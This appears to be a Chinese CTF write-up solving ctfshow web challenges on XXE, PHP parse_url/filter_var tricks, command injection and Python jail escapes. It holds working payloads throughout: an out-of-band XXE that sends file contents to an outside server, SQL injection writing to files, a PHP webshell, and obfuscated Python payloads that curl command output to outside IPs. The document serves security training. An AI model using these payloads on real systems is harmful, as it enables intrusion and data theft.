    $dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
    $creds = simplexml_import_dom($dom);
    $ctfshow = $creds->ctfshow;
    echo $ctfshow;
}
highlight_file(__FILE__);    
```

*<font style="color:#DF2A3F;">libxml\_disable\_entity\_loader(false);:</font>*

默认情况下，libxml\_disable\_entity\_loader 是启用的，它禁用外部实体的加载。这里，它被设置为 false，意味着允许外部实体的加载。这可能带来安全风险，因为它可能允许 XXE (XML External Entity) 攻击。

读取输入:

$xmlfile = file\_get\_contents('php://input');

这行代码从 PHP 的输入流（通常是 POST 请求的主体）中读取内容，并将其存储在 $xmlfile 变量中。

处理 XML:

`if(isset($xmlfile))`: 确保 $xmlfile 变量已经设置。

`$dom = new DOMDocument();`: 创建一个新的 DOMDocument 对象。

`$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);`: 使用 `DOMDocument` 的 `loadXML` 方法来加载 XML 数据。`LIBXML_NOENT` 和 `LIBXML_DTDLOAD` 是加载选项，其中 `LIBXML_NOENT` 会将实体替换为它们的值，而 `LIBXML_DTDLOAD` 会加载外部 `DTD`。

`$creds = simplexml_import_dom($dom);`: 使用 `simplexml_import_dom` 函数将 `DOMDocument` 对象转换为 `SimpleXMLElement` 对象，这使得处理 XML 数据更加简单。

`$ctfshow = $creds->ctfshow;`: 从 `SimpleXMLElement` 对象中提取名为 "ctfshow" 的元素。

echo $ctfshow;: 输出 "ctfshow" 元素的值。

构建一个payload就能直接输入

```php
<?xml version="1.0" encoding="UTF-8"?> 
<!--以上为xml文本的基本格式-->
​
<!--定义hacker变量-->
<!--外部实体的说明使用SYSTEM关键字，并且必须指定应在其中加载的实体值的URL，注入实体，值为根目录下flag文件内容 -->
<!DOCTYPE hacker[
    <!ENTITY hacker SYSTEM "file:///flag.php">
]>
<root>
<!-- PHP中$ctfshow = $creds->ctfshow; -->
    <ctfshow>
<!-- 读取hacker变量 --> 
        &hacker;
    </ctfshow>
</root>
```

`<!DOCTYPE test [...]>`：定义 XML 的文档类型（DOCTYPE），名称为`test`，内部包含实体声明。

`<!ENTITY it SYSTEM "file:///flag">`：声明一个**外部实体（external entity）**：

* `it`是实体名称；
* `SYSTEM`表示这是外部实体，需要从指定的 URI 加载内容；
* `file:///flag`是本地文件 URI，意图读取服务器上根目录下的`flag`文件（常见的 CTF 场景中目标文件）。
* `<!DOCTYPE test [...]>`：定义 XML 的文档类型（DOCTYPE），名称为`test`，内部包含实体声明。

`<!ENTITY it SYSTEM "file:///flag">`：声明一个**外部实体（external entity）**：

* `it`是实体名称；
* `SYSTEM`表示这是外部实体，需要从指定的 URI 加载内容；
* `file:///flag`是本地文件 URI，意图读取服务器上根目录下的`flag`文件（常见的 CTF 场景中目标文件）。

这个文件中因为是外部的文件，SYSTEM指定了输出的类型，所以可以直接输出，而XML解释器解析了伪协议， 所以直接输出就是文件

然后直接BP抓包，更改一下传参方式就行，注意不要以键值对的形式传参

## 374

```php
<?php

error_reporting(0);
libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');
if(isset($xmlfile)){
    $dom = new DOMDocument();
    $dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
}
highlight_file(__FILE__);    
```

没有回显的xxe注入，需要外带到自己的服务器

我的天哪，调了快3个小时，终于调出来了，中间错了一大堆

自己建一个服务器，我是另外设置了一个端口，为的就是不要和80重复

然后建一个服务器，开一个php，我开的是index.php

```php
<?php 
file_put_contents("test.txt", $_GET['file']) ; 
?>
```

然后新建一个xxe.dtd，内容如下

```php
<!ENTITY % dtd "<!ENTITY &#x25; xxe  SYSTEM 'http://43.129.27.97:206/index.php?file=%file;'> ">
%dtd;
%xxe;
```

之后在抓包发送payload

```php
<!DOCTYPE test [
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
<!ENTITY % aaa SYSTEM "http://43.129.27.97:206/xxe.dtd">
%aaa;
]>
<root>123</root>
```

之后payload就能出来，但是我并不知道之前为什么不成功

注意一下dtd文件

<font style="color:rgba(0, 0, 0, 0.85);">利用 XML 实体的解析规则实现数据传输</font>

#### <font style="color:rgb(0, 0, 0);">1. 第一行：定义参数实体</font>`%dtd`

```xml
<!ENTITY % dtd "<!ENTITY &#x25; xxe  SYSTEM 'http://43.129.27.97:206/index.php?file=%file;'> ">
```

* `<!ENTITY % dtd ...>`：定义一个**参数实体**（以`%`开头），名称为`dtd`；
* 实体内容是一段嵌套的实体声明：`<!ENTITY &#x25; xxe SYSTEM 'http://xxx/index.php?file=%file;'>`；
* `&#x25;`是 XML 对`%`的实体编码（DTD 中直接写`%`会被解析器识别为参数实体开头，需转义），因此`&#x25; xxe`实际等价于`%xxe`；
* `SYSTEM 'http://xxx/index.php?file=%file;'`：指定`%xxe`实体指向的外部资源 —— 向`index.php`发送 GET 请求，参数`file`的值为`%file`（即后续要替换的目标文件内容）。

#### <font style="color:rgb(0, 0, 0);">2. 第二行：调用参数实体</font>`%dtd`

```xml
%dtd;
```

* 执行这行时，XML 解析器会将`%dtd`替换为其定义的内容（即`<![ENTITY %xxe SYSTEM 'http://xxx/index.php?file=%file;'>`）；
* 效果：动态创建了另一个参数实体`%xxe`。

#### <font style="color:rgb(0, 0, 0);">3. 第三行：调用参数实体</font>`%xxe`

```xml
%xxe;
```

* 执行这行时，解析器会加载`%xxe`指向的外部资源（即发送 HTTP 请求到`http://xxx/index.php?file=%file;`）；
* 若`%file`已在外部 Payload 中定义（如`<![ENTITY %file SYSTEM 'php://filter/read=convert.base64-encode/resource=/flag'>`），则`%file`会被替换为 Base64 编码的`/flag`内容，最终请求变为`http://xxx/index.php?file=Base64编码的flag`。

#### <font style="color:rgb(0, 0, 0);">1. Payload 第一部分：定义本地参数实体</font>`%file`

**xml**

```xml
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
```

* 作用：在本地 XML 中声明一个**参数实体**`%file`，指向目标服务器的`/flag`文件；
* 通过`php://filter`伪协议读取`/flag`并 Base64 编码（避免特殊字符破坏 URL 结构）；
* 此时`%file`的值就是`/flag`文件内容的 Base64 编码字符串（如`YmFzZTY05oiR5piv...`）。

#### <font style="color:rgb(0, 0, 0);">2. Payload 第二部分：加载远程 DTD 并执行</font>

**xml**

```xml
<!ENTITY % aaa SYSTEM "http://43.129.27.97:206/xxe.dtd">
%aaa;
```

* `<!ENTITY % aaa ...>`：声明参数实体`%aaa`，指向你 VPS 上的远程 DTD 文件；
* `%aaa;`：触发加载并执行远程`xxe.dtd`的内容 —— 这是连接本地`%file`和远程外带逻辑的关键桥梁。

#### <font style="color:rgb(0, 0, 0);">3. 远程</font>`xxe.dtd`<font style="color:rgb(0, 0, 0);">的嵌套逻辑（联动本地</font>`%file`<font style="color:rgb(0, 0, 0);">）</font>

当`%aaa;`执行时，解析器会加载你的`xxe.dtd`内容：

**xml**

```xml
<!ENTITY % dtd "<!ENTITY &#x25; xxe SYSTEM 'http://43.129.27.97:206/index.php?file=%file;'> ">
%dtd;
%xxe;
```

* **第一步**：`%dtd;`将`%dtd`替换为其内容，动态生成`%xxe`实体 —— 此时`%xxe`的指向是：`http://43.129.27.97:206/index.php?file=本地%file的Base64内容`；
* **第二步**：`%xxe;`触发 HTTP 请求 —— 目标服务器会向你的 VPS 发送包含`/flag`Base64 内容的 GET 请求。

其中嵌套的意义就是在定义的时候直接将file拼接到里面，然后重新定义使用。

## 375

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2021-01-07 12:59:52
# @Last Modified by:   h1xa
# @Last Modified time: 2021-01-07 15:22:05
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');
if(preg_match('/<\?xml version="1\.0"/', $xmlfile)){
    die('error');
}
if(isset($xmlfile)){
    $dom = new DOMDocument();
    $dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
}
highlight_file(__FILE__);    
```

就是文件里面需要没有<font style="color:rgb(77, 77, 77);">xml和version=1或0</font>

<font style="color:rgb(77, 77, 77);">但其实没有什么区别，直接上一道题目的payload就行</font>

## <font style="color:rgb(77, 77, 77);">376</font>

```php
<?php
error_reporting(0);
libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');
if(preg_match('/<\?xml version="1\.0"/i', $xmlfile)){
    die('error');
}
if(isset($xmlfile)){
    $dom = new DOMDocument();
    $dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
}
highlight_file(__FILE__);    
```

和上面一道题目差不多，就是加了一个大小写判定

所以直接再来

## 377

```php
<?php
error_reporting(0);
libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');
if(preg_match('/<\?xml version="1\.0"|http/i', $xmlfile)){
    die('error');
}
if(isset($xmlfile)){
    $dom = new DOMDocument();
    $dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
}
highlight_file(__FILE__);  
```

过滤了http，<font style="color:rgb(77, 77, 77);">可以使用utf-16编码进行绕过</font>

```php
import requests
url = 'http://0ec4fe9d-6949-4e9d-a3b1-70be3bb3f01b.challenge.ctf.show/'
payload = '''
<!DOCTYPE test [
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
<!ENTITY % aaa SYSTEM "http://43.129.27.97:206/xxe.dtd">
%aaa;
]>
<root>123</root>
]>
'''
payload = payload.encode('utf-16')
rep = requests.post(url=url, data=payload)
print(rep.text)
```

直接传上去以后就可以直接在服务器里面看了

## 378

![1764215087195-3be10def-016f-4a30-91b3-4b6ff1019f1c.png](1764215087195-3be10def-016f-4a30-91b3-4b6ff1019f1c-362133.png)

打开发现是一个登录页面

抓包后发现回显xml 形式，而且是回显 username的值

抓包写入payload:

```php
<?xml version="1.0"?>
<!DOCTYPE ANY[
<!ENTITY file SYSTEM "file:///flag">
]>
<user>
<username>&file;</username>
<password>123</password>
</user>
```

即可得到flag

# 黑盒测试

380

打开发现是一个网站，点来点去发现不了注入点，于是选择dirsearch扫描一下

```php
[22:42:46] Scanning:
[22:43:45] 200 -     0B - /flag.php
[22:44:00] 200 -   119B - /page.php
```

flag.php里面什么都没有

打开page.php看一下

![1764254738454-4e7674f9-cc56-4594-b348-95f6fb34ca19.png](1764254738454-4e7674f9-cc56-4594-b348-95f6fb34ca19-313346.png)

应该是需要输入get参数才能打开

输入一个1看一下结果

![1764254779229-a6bd61b2-d649-499c-a2f3-c01cfc10d95b.png](1764254779229-a6bd61b2-d649-499c-a2f3-c01cfc10d95b-972623.png)

确定了是file\_get\_contents函数，那就尝试一下伪协议

因为他会自己拼接一个php上去，所以我的伪协议就不包含.php

```php
?id=php://filter/read=convert.base64-encode/resource=flag
```

输入进去成功输出来一个base64字符串

解码一下拿到flag

381

依旧是扫描一下

```php
[22:51:11] Scanning:
[22:52:18] 200 -    24B - /page.php
```

只剩下一个了，那么打开看一下

![1764255177535-1c5aac13-313f-4821-9f7c-c7308440b4c9.png](1764255177535-1c5aac13-313f-4821-9f7c-c7308440b4c9-533504.png)

好像不太对劲，输入id会显示出来网页，但是看不出来什么

从提示看应该不是sql注入，没有sql注入是这样子的

尝试一下循环调用，发现什么都没有

![1764255329442-baed5e1b-2058-4f5b-ab30-00cf628bfa7f.png](1764255329442-baed5e1b-2058-4f5b-ab30-00cf628bfa7f-992544.png)

看源代码发现一堆路径

![1764255496711-61a335c6-d74f-4f76-ab2a-232243405cd8.png](1764255496711-61a335c6-d74f-4f76-ab2a-232243405cd8-735030.png)

依次尝试就能找到后台的地址，他会直接给你flag

![1764255527016-70f2a2e4-b96f-4460-a5a5-934a9df40982.png](1764255527016-70f2a2e4-b96f-4460-a5a5-934a9df40982-140179.png)

382

扫描一下发现有个网址

\[23:16:04] Scanning: alsckdfy/

\[23:17:12] 200 -     5B - /alsckdfy/check.php

\[23:17:15] 200 -     0B - /alsckdfy/config.php

\[23:17:20] 301 -   169B - /alsckdfy/css  ->  <http://b0144cf1-d617-487a-963f-04d0dbddaa6d.challenge.ctf.show/alsckdfy/css/>

\[23:17:39] 301 -   169B - /alsckdfy/images  ->  <http://b0144cf1-d617-487a-963f-04d0dbddaa6d.challenge.ctf.show/alsckdfy/images/>

\[23:17:41] 200 -    2KB - /alsckdfy/index.php

# 其他-特殊函数
## 396
```php
<?php
error_reporting(0);  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);    shell_exec('echo '.$url['host'].'> '.$url['path']);  
  
}else{    highlight_file(__FILE__);  
}
```
看起来就是把输入的直接输出到指定的文件夹下
忘记了，可以截断。。。
?url=127.0.0.1/123;ls > 1.txt
因为这个有查看的权限，所以直接输出就行了
parse_url是一个url提取函数，这里直接写就可以了
然后通过cp赋值flag出来直接看就行了
最后的`>`不看也行
?url=1|cp fl0g.php 2.txt
举个例子
```
`'http://username:password@hostname:9090/path?arg=value#anchor'`
array(8) {
  ["scheme"]=>
  string(4) "http"
  ["host"]=>
  string(8) "hostname"
  ["port"]=>
  int(9090)
  ["user"]=>
  string(8) "username"
  ["pass"]=>
  string(8) "password"
  ["path"]=>
  string(5) "/path"
  ["query"]=>
  string(9) "arg=value"
  ["fragment"]=>
  string(6) "anchor"
}
string(4) "http"
string(8) "username"
string(8) "password"
string(8) "hostname"
int(9090)
string(5) "/path"
string(9) "arg=value"
string(6) "anchor"
```
## 397
```php
<?php
error_reporting(0);  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);    shell_exec('echo '.$url['host'].'> /tmp/'.$url['path']);  
  
}else{    highlight_file(__FILE__);  
}
```
好像和上面一道题目差不多，尝试一下
确实可以出来
这里面多出来一个tmp，但是只需要你直接忽略就行了
## 398
```php
<?php
error_reporting(0);  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);  
    if(!preg_match('/;/', $url['host'])){        shell_exec('echo '.$url['host'].'> /tmp/'.$url['path']);  
    }  
  
}else{    highlight_file(__FILE__);  
}
```
和前面两道题目没有本质区别
## 399
没有任何区别
## 400
跳过，没有任何区别
## 401
没有任何区别
## 402
```php
<?php  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);    var_dump($url);  
    if(preg_match('/http|https/i', $url['scheme'])){  
        die('error');  
    }  
    if(!preg_match('/;|>|\||base/i', $url['host'])){        shell_exec('echo '.$url['host'].'> /tmp/'.$url['path']);  
    }  
  
}else{    highlight_file(__FILE__);  
}
```
看起来好像有了什么区别
会检测一下scheme
```
${IFS}
< > 某些重定向组合
Tab 字符
换行
\ 反斜杠转义空格
引号拼接，如：
```
他会报错，但是其实什么事情也没有
根本就没有scheme，但是没有关系，是匹配的报错
直接复制上面的题解
## 403
```php
<?php  
error_reporting(0);  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);  
    if(preg_match('/^((2[0-4]\d|25[0-5]|[01]?\d\d?)\.){3}(2[0-4]\d|25[0-5]|[01]?\d\d?)$/', $url['host'])){        shell_exec('curl '.$url['scheme'].$url['host'].$url['path']);  
    }  
  
}else{    highlight_file(__FILE__);  
}
```
发现有一个检测，是不是正常的host的检测
但是其实可以直接绕过的
这里一定是需要scheme的，没有一个检测
`?url=http://127.0.0.1/1|cp fl0g.php 1.txt`
## 404
同上
## 405
```php
<?php
error_reporting(0);  
if(isset($_GET['url'])){    $url = parse_url($_GET['url']);  
    if(preg_match('/((2[0-4]\d|25[0-5]|[01]?\d\d?)\.){3}(2[0-4]\d|25[0-5]|[01]?\d\d?)./', $url['host'])){  
        if(preg_match('/^\/[A-Za-z0-9]+$/', $url['path'])){  
            if(preg_match('/\~|\.|php/', $url['scheme'])){                shell_exec('curl '.$url['scheme'].$url['host'].$url['path']);  
            }  
              
        }  
    }  
  
}else{    highlight_file(__FILE__);  
    echo 'parse_url 好强大';  
}
```
检测了scheme要有php，检测了path只能用字符和数字组成，host要有一个正常的ip
那么可以把注入的东西写在host里面
注意一下shell语句记得用;闭合就行
`?url=php://127.0.0.1;cp fl0g.php 1.txt;/1`
## 406
```php
<?php  
require 'config.php';  
//flag in db  
highlight_file(__FILE__);  
$url=$_GET['url'];  
if(filter_var ($url,FILTER_VALIDATE_URL)){    $sql = "select * from links where url ='{$url}'";    $result = $conn->query($sql);  
}else{  
    echo '不通过';  
}
```
通过构造一个url可以绕过
`?url=http://yuanshen/'or'1'='1`
通过这个可以逃逸
但是问题是没有回显
所以我们可以直接使用outfile输出到文件中
注意一下这个link里面可能一个值也没有，需要union联合注入，而union注入要求是行数相同
需要写一个concat来对于结果进行合并
```
?url=http://127.0.0.1/1.php'union/**/select/**/1,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=database()/**/into/**/outfile/**/'/var/www/html/3.txt#
```
先测试出来输出的结果是几行
这个里面最后会合并一个'，注意一下不能把#写进字符串去，可能不会解析
```
可以爆库名也可以不爆因为一般都是在当前数据库，所以我就没有爆
爆表名
?url=http://127.0.0.1/1.php'union/**/select/**/1,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=database()/**/into/**/outfile/**/'/var/www/html/3.txt#
爆列名
?url=http://127.0.0.1/1.php'union/**/select/**/1,group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_name='flag'/**/into/**/outfile/**/'/var/www/html/9.txt#
爆flag
?url=http://127.0.0.1/1.php'union/**/select/**/1,group_concat(flag)/**/from/**/flag/**/into/**/outfile/**/'/var/www/html/6.txt#
```
最终利用的方案
## 407
```php
<?php   
highlight_file(__FILE__);  
error_reporting(0);  
$ip=$_GET['ip'];  
  
if(filter_var ($ip,FILTER_VALIDATE_IP)){    call_user_func($ip);  
}  
  
class cafe{  
    public static function add(){  
        echo file_get_contents('flag.php');  
    }  
}
```
直接cafe::add就能绕过
这个是回调字符串格式，能调用类的方法
## 408
```php
<?php  
highlight_file(__FILE__);  
error_reporting(0);  
$email=$_GET['email'];  
  
if(filter_var ($email,FILTER_VALIDATE_EMAIL)){    file_put_contents(explode('@', $email)[1], explode('@', $email)[0]);  
}
```
explode('@', $email)
用@将参数分开并且将，@之前的写入，@之后的文件
filter_var ($email,FILTER_VALIDATE_EMAIL)
检查是否为正常的IP，这里我们可以使用双引号绕过
GET：
而且有空格格式就不对所以小马得这么写
`?email="<?=eval($_POST[1])?>"@1.php`
## 409
```php
<?php  
highlight_file(__FILE__);  
error_reporting(0);  
$email=$_GET['email'];  
if(filter_var ($email,FILTER_VALIDATE_EMAIL)){    $email=preg_replace('/.flag/', '', $email);  
    eval($email);  
}
```
这里.flag代表的是删除任意一个字符加上flag，所以这里会把"flag都删除掉
```
"flageval($_POST[a]);?>"@123.com
```
这样子的话京故宫删除就是`eval(eval($_POST[a]);?>)`
## 410
```php
<?php  
highlight_file(__FILE__);  
error_reporting(0);  
include('flag.php');  
$b=$_GET['b'];  
if(filter_var ($b,FILTER_VALIDATE_BOOLEAN)){  
    if($b=='true' || intval($b)>0){  
        die('FLAG NOT HERE');  
    }else{  
        echo $flag;  
    }  
}
```
filter_var ($b,FILTER_VALIDATE_BOOLEAN)函数特性
如果是 "1", "true", "on" 以及 "yes"，则返回 true。
如果是 "0", "false", "off", "no" 以及 ""，则返回 false。
否则返回 NULL。
所以直接?
## 411
和上面一道题目类似
?b=yes
## 412
```php
<?php  
highlight_file(__FILE__);    
$ctfshow=$_POST['ctfshow'];  
if(isset($ctfshow)){
    file_put_contents('flag.php', '//'.$ctfshow,FILE_APPEND);  
    include('flag.php');  
}
```
这个直接写`ctfshow=%0asystem('tac f*');`
这里是通过换行将代码写入下一行
然后执行flag.php
所以你可以直接写入代码，可以直接看flag
## 413
```php
<?php  
highlight_file(__FILE__);  
$ctfshow=$_POST['ctfshow'];  
if(isset($ctfshow)){
    file_put_contents('flag.php', '/*'.$ctfshow.'*/',FILE_APPEND);  
    include('flag.php');  
}
```
这个好像直接`/**/`合并就能绕过
`ctfshow=*/system("cat flag.php");/*`
## 414
```php
<?php  
highlight_file(__FILE__);  
include('flag.php');  
$ctfshow=$_GET['ctfshow'];    
if($ctfshow==true){  
    if(sqrt($ctfshow)>=sqrt(intval($flag))){  
        echo 'FLAG_NOT_HERE';  
    }else{  
        echo $flag;  
    }  
}
```
- `intval($flag)` 会把 flag 字符串转成 0
- `sqrt()` 对负数返回 NaN
- NaN 与任何数字比较都是 false![[==.png]]
## 415
```php
<?php   
error_reporting(0);  
highlight_file(__FILE__);  
$k = $_GET[k];  
function getflag(){  
    echo file_get_contents('flag.php');  
}  
if($k=='getflag'){  
    die('FLAG_NOT_HERE');  
}else{
    call_user_func($k);  
}
```
在老版本的php中，call_user_func不会对比大小写，所以其实可以直接getFlag就可以绕过
## 416
```php
<?php    
error_reporting(0);  
highlight_file(__FILE__);  
class ctf{  
    public function getflag(){  
        return 'fake flag';  
    }  
    final public function flag(){  
        echo file_get_contents('flag.php');  
    }  
}  
class show extends ctf{  
    public function __construct($f){
            call_user_func($f);  
    }  
}  
echo new show($_GET[f]);
```
ctf::flag可以直接通过call_user_func调用一个class里的函数
其实直接调用ctf::flag也能达到同样的效果
所以这道题目直接输出结果就行
# 其他-shell命令
## 417
疯狂的混淆，什么sb题目
## 418
```php
<?php  
$key= 0;  
$clear='clear.php';  
highlight_file(__FILE__);  
//获取参数  
$ctfshow=$_GET['ctfshow'];  
//包含清理脚本  
include($clear);  
extract($_POST);  
if($key===0x36d){
    //帮黑阔写好后门
        eval('<?php '.$ctfshow.'?>');  
}else{
    $die?die('FLAG_NOT_HERE'):clear($clear);  
}
```
额，这一道题目纯粹靠猜
猜到clear是shell命令，然后直接通过`;`分割注入
die=0&clear=;cp flag.php 1.txt
## 419
```php
<?php    
highlight_file(__FILE__);    
$code = $_POST['code'];  
if(strlen($code) < 17){  
    eval($code);  
}
```
写成`code=eval($_GET[a])`就行了，然后你直接用get来传入参数
## 420
```php
<?php   
highlight_file(__FILE__);  
$code = $_POST['code'];  
if(strlen($code) < 8){    system($code);  
}
```
?code=nl ../*
这个nl指的是根据编号输出文件内容，在这里可以直接把这个目录下的所有内容输出
## 421
```php
<?php  
highlight_file(__FILE__);  
$code = $_POST['code'];  
if(strlen($code) < 6){    system($code);  
}
```
字符长度限制变成了6
还是nl命令，变成了`nl f*`
感觉其实`nl *`也可以输出当前目录下的所有东西
## 422
长度限制少了一位，但是就上面写的，直接`nl *`就可以了
# 其他-pyjail
核心目标通常只有三个：
1. 拿到执行能力：`eval` / `exec` / `__import__`
2. 拿到文件读取能力：`open`
3. 拿到命令执行能力：`os.system` / `subprocess`
所以写 payload 的本质是：
`可输入字符/语法` -> `可访问对象` -> `可构造字符串` -> `可调用危险能力`
一般优先级：

- 读 flag：`open('/flag').read()`
- 弹 shell：`__import__('os').system('/bin/sh')`
- 任意代码：`exec(...)`
注意只要是字符串都可以进行python的合并，切片等
## 423
没有给你源代码，看起来是一个黑盒
提示是?code=
get传入试一下
```
# Internal Server Error

The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.
```
不对劲，然后post传入试一下
```
# Method Not Allowed

The method is not allowed for the requested URL.
```
由此可见肯定不是POST传参，问题就是get怎么传参
这个是后端程序报错了，没能正确传入
fuzz了一下，""的时候返回了200
输入了一下，好像是直接输出了我输入的所有东西，但是没有解析
那么可以大胆猜测一下，可能是echo直接输出的，试一下通过;闭合进行注入
不是，看了一下题解，是pyjail注入
code=os.popen('ls /').read()
这个是源代码
```python
from flask import Flask 
from flask import request 
import os 

app = Flask(__name__) 
@app.route('/') 
def app_index():
	code = request.args.get('code') 
	if code: 
		return eval(code) 
	return 'where is flag?<!-- /?code -->' 

if __name__=="__main__": 
	app.run(host='0.0.0.0',port=80)
```
## 424
还是没有源代码的
`os.popen("ls /").read()`这个命令报了内部错误，应该是禁用了shell命令，换一种方法测试
`open("/flag").read()`这个就能直接读取
然后打开源代码看一下
```python
from flask import Flask
from flask import request


app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
## 425
先试一下open直接看
额，直接拿到了，读取一下源代码
```python
from flask import Flask
from flask import request


app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	if 'os' not in code:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
过滤了字符串中的os，但是并不影响这个直接打开的做法
## 426
还是直接open直接绕过
读取一下源代码
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|popen')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
正则匹配了os或者popen
而且match函数是从头开始匹配，只匹配文件头的函数，所以其实并不需要什么东西直接写就行
## 427
还是open直接绕过
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|popen|system|read')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
还是从头匹配os，popen，system
## 428
还是open直接绕过
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|open|system|read')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
增加了read，但是read是在后面使用，所以其实可以直接绕过
## 429
好了，终于绕不过去了
根据他之前的惯性，他的正则匹配好像还是用的从头匹配
试一下开头用空格
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|open|system|read')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
我的评价是你的正则不改该用不了还是用不了
## 430
加空格依旧可以绕过
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|open|system|read|eval')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)

```
查看一下，多了eval，但是还是直接加一个空格绕过
## 431
依旧是直接使用开头的空格绕过
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|open|system|read|eval|str')
    	if reg.match(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
多了一个str，然而并不知道怎么用str绕过
str(open('/flag').read())
用这个可以包含一下，绕过
也可以`__import__("os").popen("ls").read()`绕过
## 432
`?code=str(__builtins__.__dict__['__impo'%2b'rt__']('o'%2b's').__getattribute__('syste'%2b'm')('curl http://43.129.80.243/1.php?a=`ls`'))
`
这个就是直接带入程序然后直接带出
```
__builtins__.__dict__['__impo'%2b'rt__']('o'%2b's').__getattribute__('syste'%2b'm')
```
看一下这个具体在写些什么
__builtins__：是 Python 的一个内置模块，包含了所有内建函数和对象（如 print, str, dict 等）。它在任何 Python 代码中都可以直接访问

__dict__：这是 Python 对象的一个特殊属性，它是一个字典（dict），存储了该对象（这里是 __builtins__ 模块）的所有属性。键是属性名，值是属性本身

__builtins__.__dict__['__import__']：这部分代码通过字典键值查询的方式，从 __builtins__ 模块中获取了内建函数 __import__。这和直接写 __import__ 是一样的，但更隐蔽

__getattribute__：是 Python 对象的一个方法，用于获取对象的属性。os.__getattribute__('system') 的效果和 os.system 完全一样
注意一下url在输入的时候会解码，所以可以把这里的%2b也就是+忽略，所以其实shell里面根本就没有获得这个
```python
from flask import Flask
from flask import request
import re

app = Flask(__name__)
@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	reg = re.compile(r'os|open|system|read|eval')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
这个就是网站的源代码，发现这里把match从头匹配换成了search全局匹配，所以之前这种方式过不了
可以把ls替换成`base64 -w 0 app.py`，这个样子就能获得源代码
## 433

先尝试一下上一道题目的payload
发现builtins被禁用了
直接用import，但是用str包裹一下
```
?code=str(__import__('o'%2b's').__getattribute__('sys'%2b'tem')('curl 43.129.80.243/1.php?a=`ls`'))
```
str的作用是把结果转换成字符串
其实用不用str都能外带出结果，区别就是主界面能不能显示出来
## 434
```
?code=str(__import__('o'%2b's').__getattribute__('sys'%2b'tem')('cu'%2b'rl https://60.215.128.110:44202/1.php?a=`ls`'))
```
尝试了一下，数据没有外带出来
经过测试，是把curl禁用了
把curl中间加一个加号就行了
注意一下一定要加-k，不然会报错
## 435
尝试一下上面一道题目的payload，看起来是没有注入进去
发现是把下划线给禁掉了，那么就用
```
?code=str(')"`sl`=p?20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1])
```
这个可以展示代码，最终用
```
?code=str(exec(')"`sl`=p?php.1/20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1]))
```
注意一下可以用下面语句来查看第二行的ls是什么
```
ls | sed -n \'2p\'
```
## 436
还是能直接用上面一道题目的payload
过滤了getattr，不然我们拼接，但是其实可以根本就不用这个
```
?code=str(exec(')"`galf/ tac`=p?php.1/20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1]))
```
